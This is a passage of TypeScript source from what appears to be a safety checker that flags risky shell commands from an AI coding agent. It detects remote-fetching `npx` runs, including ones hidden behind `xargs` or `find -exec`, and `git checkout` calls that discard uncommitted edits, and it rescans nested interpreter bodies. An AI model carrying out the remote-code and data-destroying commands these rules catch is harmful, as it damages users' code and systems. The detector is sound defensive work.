      continue;
    }
    const run = behindRunner(list);
    if (!NPX_NAMES.has(baseName(run[0] ?? ''))) continue;
    const args = run.slice(1);
    // Only a lone version flag is inert: `npx --version cowsay` is left to the fetch rules. Kept out
    // of `INERT_VERSION_SEGMENTS`, which would also admit it in plan mode and to the network.
    const redirect = args.findIndex(a => REDIRECT_WORD_RE.test(a));
    const own = redirect < 0 ? args : args.slice(0, redirect);
    if (own.length === 1 && NPX_VERSION_FLAGS.has(own[0]) && run === list) continue;
    if (!dir || !runsLocalBin(args, dir)) return REMOTE_EXEC_LABEL;
  }
  return undefined;
}

function baseName(word: string): string {
  return word.slice(word.lastIndexOf('/') + 1);
}

// The command `xargs` or `find -exec` runs, which is an argument to them and still an execution:
// `ls | xargs npx cowsay` fetches. Any other list comes back as it is.
function behindRunner(list: string[]): string[] {
  const name = baseName(list[0] ?? '');
  let at = 0;
  if (name === 'xargs') {
    at = 1;
    while (at < list.length && list[at].startsWith('-'))
      at += XARGS_VALUE_FLAGS.has(list[at]) ? 2 : 1;
  } else if (name === 'find') {
    at = list.findIndex(w => FIND_EXEC_FLAGS.has(w)) + 1;
  }
  if (at === 0) return list;
  for (let next = skipCarrier(list, at); next >= 0; next = skipCarrier(list, at)) at = next;
  return list.slice(at);
}

function runsLocalBin(args: string[], dir: string): boolean {
  for (const a of args) {
    if (a.startsWith('-')) {
      if (NPX_FETCH_FLAG_RE.test(a)) return false;
      continue;
    }
    if (/[@/\\$]/.test(a)) return false;
    return hasLocalBin(dir, a);
  }
  return false;
}

// npm exec resolves a project binary from the nearest node_modules/.bin walking up.
function hasLocalBin(dir: string, bin: string): boolean {
  for (let d = dir; ; d = dirname(d)) {
    if (existsSync(join(d, 'node_modules', '.bin', bin))) return true;
    if (dirname(d) === d) return false;
  }
}

// `git checkout App.tsx` discards the file's uncommitted edits exactly like the `--` form above,
// and it ran unprompted in a real session. Only the tree can tell it from `git checkout main`: an
// operand that exists as a path and does not resolve as a commit is a pathspec. A branch that
// exists only on a remote (checkout's DWIM create) reads as a path and prompts once — the safe
// side of the ambiguity.
const CHECKOUT_BRANCH_FLAGS = new Set(['-b', '-B', '--orphan']);
const CHECKOUT_LABEL = 'Discard working-tree changes (git checkout -- <path>)';

function checkoutPathLabel(command: string, cwd: string | undefined): string | undefined {
  if (!cwd || !/\bgit\b[^&;|]*\bcheckout\b/.test(command)) return undefined;
  for (const { dir, words } of segmentsWithDir(command, cwd)) {
    const g = words.indexOf('git');
    if (g < 0) continue;
    let d = dir;
    let i = g + 1;
    for (; i < words.length && words[i].startsWith('-'); i++) {
      if (words[i] === '-C' && words[i + 1]) d = resolve(d, expandHome(words[++i]));
      else if (words[i] === '-c') i++;
    }
    if (words[i] !== 'checkout') continue;
    const args = words.slice(i + 1);
    if (args.some(a => CHECKOUT_BRANCH_FLAGS.has(a))) continue;
    for (const a of args) {
      if (a.startsWith('-') || !existsSync(resolve(d, a))) continue;
      if (!resolvesAsCommit(a, d)) return CHECKOUT_LABEL;
    }
  }
  return undefined;
}

function resolvesAsCommit(name: string, dir: string): boolean {
  try {
    execFileSync('git', ['rev-parse', '--verify', '--quiet', `${name}^{commit}`], {
      cwd: dir,
      stdio: 'ignore',
      timeout: 2000,
    });
    return true;
  } catch {
    return false;
  }
}

// `cwd` is the directory the command runs in; without it the two working-tree checks above fall
// back to what the text alone can say.
export function detectDangerousPatterns(command: string, cwd?: string): string[] {
  return detectAtDepth(command, 0, cwd);
}

function detectAtDepth(rawCommand: string, depth: number, cwd: string | undefined): string[] {
  // Every pattern below matches the literal command text, which is what makes them hard to fool —
  // and why they fire on prose that is only ever going to be read. Markdown the command is writing
  // (`cat > CHANGELOG.md`, a `gh pr create --body`) is blanked first, length- and newline-preserving,
  // so the scan runs unchanged on everything that could still execute (#644). What it keeps is the
  // substitutions inside that text, which the shell does run.
  const command = maskMarkdownData(rawCommand);
  // A shell's `-c` program pastes nothing: a heredoc there can be a `$(cat <<'EOF' …)` whose
  // output IS the program, and the shell that runs it was named one level up, out of sight here.
  // The two per-segment readers below want the same strips, and each one is a walk, so they are read
  // once here and handed to both (#794). The pattern scan wants the same reading — the text the
  // shell RUNS, not the text it passes along (see `dataRanges`).
  const data = verbData(command);
  let ranges: DataRange[] | undefined;
  const spans = () => (ranges ??= dataRanges(command, data, depth === 0));
  const hits: string[] = [];
  for (const { re, label, content } of DANGER_PATTERNS) {
    if (hits.includes(label)) continue;
    if (content ? re.test(command) : patternFires(re, command, spans)) hits.push(label);
  }
  const reads = segmentReads(verbSegments(command, data, depth === 0));
  for (const label of [
    ...verbLabels(reads),
    remoteExecLabel(reads, cwd),
    checkoutPathLabel(command, cwd),
  ]) {
    if (label && !hits.includes(label)) hits.push(label);
  }
  // The long-tail fallback only speaks up when nothing more specific did, so a `pip install`
  // reports one precise label instead of two overlapping ones. Every install/uninstall label
  // above contains the word, which is what makes this cheap test sufficient.
  if (!hits.some(h => /install/i.test(h))) {
    const generic = genericPackageLabel(reads);
    if (generic) hits.push(generic);
  }
  // One level of recursion only: a model confused enough to nest two carriers is not the case
  // this defends against, and each level costs precision. A label the outer command already
  // reported is not repeated with a prefix — most patterns here match the literal text, so the
  // prefixed form is signal only when the outer pass genuinely could not see it.
  if (depth === 0) {
    for (const { context, body, interp } of nestedBodies(command)) {
      const inner = detectAtDepth(body, 1, cwd);
      if (interp) {
        for (const label of interpreterBodyLabels(body, cwd)) {
          if (!inner.includes(label)) inner.push(label);
        }
      }
      addNested(hits, context, inner);
    }
    // A program pasted onto an interpreter's stdin is the one nested body the outer pass refuses to
    // read (#699), so it is read here instead — and ONLY through `interpreterBodyLabels`: the body
    // itself is never handed to `detectAtDepth`, which is what keeps a `;` in one of its string
    // literals from splitting a segment into a verb.
    for (const { context, body } of stdinBodies(command)) {
      addNested(hits, context, interpreterBodyLabels(body, cwd));
    }
  }
  return hits;
}

// What an interpreter's own body says on top of what its text says as a command: the stdlib patterns
// above, and the commands the body actually hands to a shell. Both are read off the body text alone,
// with no dependence on where its quote spans are — which is what makes this the one reading that is
// safe on a PASTED body, where the shell has not quote-parsed anything and a `;` in a string literal
// is not marked as data (#699).
function interpreterBodyLabels(body: string, cwd: string | undefined): string[] {
  const labels: string[] = [];
  for (const { re, label } of INTERPRETER_BODY_PATTERNS) {
    if (re.test(body)) labels.push(label);
  }
  for (const call of shellOutStrings(body)) {
    for (const label of detectAtDepth(call, 1, cwd)) {
      if (!labels.includes(label)) labels.push(label);
    }
  }
  return labels;
}

// The prefixed form of every label a nested body earned.
function addNested(hits: string[], context: string, inner: string[]): void {
  for (const label of inner) {
    const prefixed = `via ${context}: ${label}`;
    if (!hits.includes(label) && !hits.includes(prefixed)) hits.push(prefixed);
  }
}
